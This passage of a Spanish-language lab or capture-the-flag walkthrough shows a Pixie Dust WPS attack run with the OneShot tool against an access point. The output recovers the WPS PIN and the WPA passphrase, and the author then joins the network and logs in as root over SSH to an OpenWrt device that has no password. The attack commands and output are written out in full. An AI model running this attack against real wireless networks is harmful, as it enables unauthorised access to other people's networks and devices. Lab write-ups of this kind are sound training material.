                 * UUID: 572cf82f-c957-5653-9b16-b5cfb298abf1
                 * Manufacturer:
                 * Model:
                 * Model Number:
                 * Serial Number:
                 * Primary Device Type: 0-00000000-0
                 * Device name:
                 * Config methods: Label, Display, Keypad
                 * Version2: 2.0
```

A continuación, llevaremos a cabo el ataque del `Pixel Dust`. En el siguiente repositorio, se encuentra la documentación de la herramienta de OneShot para poder aplicar los parametros correspondientes.
Documentación: https://github.com/fulvius31/OneShot
```sh
root@attica01:/tmp$ python3 oneshot.py -i wlan0 -b 02:00:00:00:01:00 -K
[*] Running wpa_supplicant…
[*] Running wpa_supplicant…
[*] Trying PIN '12345670'…
[*] Scanning…
[*] Authenticating…
[+] Authenticated
[*] Associating with AP…
[+] Associated with 02:00:00:00:01:00 (ESSID: plcrouter)
[*] Received Identity Request
[*] Sending Identity Response…
[*] Received WPS Message M1
[P] E-Nonce: 2D0A0229540566E2D898223579442C69
[*] Sending WPS Message M2…
[P] PKR: CCD6F2A4BEB5F37B8B67441C28D7E61528354216A7A24BCB2E7FB39C881F59D06AAC2CFE8CE2271221757E007001DCCA65E0A16D61EB694FB436508E180B73CEEF14C168F4C715B9873113167BB57CA0198FA564C6FDA6A5DD02784E6551DBA26D62DF9C61BBD9CD73A8E978CE807C8FC96AEFE64E85022781F6AF743D9657775706A39AD3C53A96C0093A2737FDC456FDAD4E558AE7E28F2A52C66112CECEC03CF745CFD1837F9708467C06EB50C0B439DD6B137D69F3AA2DF7D4A5CF8F37AE
[P] PKE: C02A99D4BE28C4B47C527E440F06013FD890144304A63D5034AB64D2FE3A0DCFE3A89FD35C22839BC263020315FFB147B18F4EA951472DD4615EA550DCDCE6CCE48BBAD32FB861737695F5E9EF1156B332A2C00B73C753CE4B93C4ABD97CD01D1D6C595CEF1B499D4603F8501FD80A496C9886F67FC55F3242804BAD19891244215DFE3D2222A59565877FFC0FF7DEB085582F9E85FCF53A5C4D37A5351A591A4BC6215A3ED8C882950C871DD979AC382CEA24B4A5502ECF95845F771AF88272
[P] AuthKey: 71B9EF50D0108BB48E8AB2154E1C7E0AFC03DE8B975D5228F343AB3EBC91FE40
[*] Received WPS Message M3
[P] E-Hash1: DD09D46F952DBB8ED8E5C4F36D6AF8399EEC91C336BD5B13CB75674E2C9D306A
[P] E-Hash2: E6A50ADF688A81F3D264026461B4F0CA7E67B45F63AB64931BDBAD154C69A84E
[*] Sending WPS Message M4…
[*] Received WPS Message M5
[+] The first half of the PIN is valid
[*] Sending WPS Message M6…
[*] Received WPS Message M7
[+] WPS PIN: '12345670'
[+] WPA PSK: 'NoWWEDoKnowWhaTisReal123!'
[+] AP SSID: 'plcrouter'
```

Una vez, tenemos recuperada la credencial, pediremos una dirección IPv4 al DHCP.
```sh
root@attica01:/tmp$ ip route
default via 10.0.3.1 dev eth0 proto dhcp src 10.0.3.52 metric 100
10.0.3.0/24 dev eth0 proto kernel scope link src 10.0.3.2
10.0.3.1 dev eth0 proto dhcp scope link src 10.0.3.52 metric 100

root@attica01:/tmp$ wpa_passphrase plcrouter 'NoWWEDoKnowWhaTisReal123!' > /tmp/plcrouter.conf

root@attica01:/tmp$ wpa_supplicant -B -c /tmp/plcrouter.conf -i wlan0
Successfully initialized wpa_supplicant
rfkill: Cannot open RFKILL control device
rfkill: Cannot get wiphy information

root@attica01:/tmp$ ip addr add 192.168.1.91/24 dev wlan0

root@attica01:/tmp$ ping -I wlan0 -c 2 192.168.1.1
PING 192.168.1.1 (192.168.1.1) from 192.168.1.91 wlan0: 56(84) bytes of data.
64 bytes from 192.168.1.1: icmp_seq=1 ttl=64 time=0.216 ms
64 bytes from 192.168.1.1: icmp_seq=2 ttl=64 time=0.087 ms

--- 192.168.1.1 ping statistics ---
2 packets transmitted, 2 received, 0% packet loss, time 1002ms
rtt min/avg/max/mdev = 0.087/0.151/0.216/0.064 ms
```

Finalmente nos conectamos al Access Point.
```sh
root@attica01:/tmp$ ssh root@192.168.1.1
The authenticity of host '192.168.1.1 (192.168.1.1)' can't be established.
ED25519 key fingerprint is SHA256:ZcoOrJ2dytSfHYNwN2vcg6OsZjATPopYMLPVYhczadM.
This key is not known by any other names
Are you sure you want to continue connecting (yes/no/[fingerprint])? yes
Warning: Permanently added '192.168.1.1' (ED25519) to the list of known hosts.


BusyBox v1.36.1 (2023-11-14 13:38:11 UTC) built-in shell (ash)

  _______                     ________        __
 |       |.-----.-----.-----.|  |  |  |.----.|  |_
 |   -   ||  _  |  -__|     ||  |  |  ||   _||   _|
 |_______||   __|_____|__|__||________||__|  |____|
          |__| W I R E L E S S   F R E E D O M
 -----------------------------------------------------
 OpenWrt 23.05.2, r23630-842932a63d
 -----------------------------------------------------
=== WARNING! =====================================
There is no root password defined on this device!
Use the "passwd" command to set up a new password
in order to prevent unauthorized SSH logins.
--------------------------------------------------
root@ap:~#
```
